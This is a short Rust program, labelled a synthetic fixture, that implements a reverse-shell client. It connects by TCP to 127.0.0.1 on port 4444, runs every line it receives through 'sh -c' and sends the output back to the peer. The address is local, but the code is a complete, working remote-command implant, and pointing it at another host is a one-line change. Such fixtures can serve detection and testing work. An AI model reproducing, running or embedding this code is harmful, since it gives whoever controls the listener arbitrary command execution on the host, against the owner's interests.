// Synthetic command-relay client fixture: connects to a peer, runs each
// received line through a shell, and returns the captured output.
use std::io::{Read, Write};
use std::net::TcpStream;
use std::process::Command;

fn run(line: &str) -> String {
    let out = Command::new("sh").arg("-c").arg(line).output().expect("spawn");
    String::from_utf8_lossy(&out.stdout).to_string()
}

fn main() {
    let mut stream = TcpStream::connect("127.0.0.1:4444").unwrap();
    let mut buf = vec![0u8; 4096];
    loop {
        let n = stream.read(&mut buf).unwrap();
        if n == 0 {
            break;
        }
        let line = String::from_utf8_lossy(&buf[..n]).trim().to_string();
        if line == "quit" {
            break;
        }
        let reply = run(&line);
        stream.write_all(reply.as_bytes()).unwrap();
    }
}
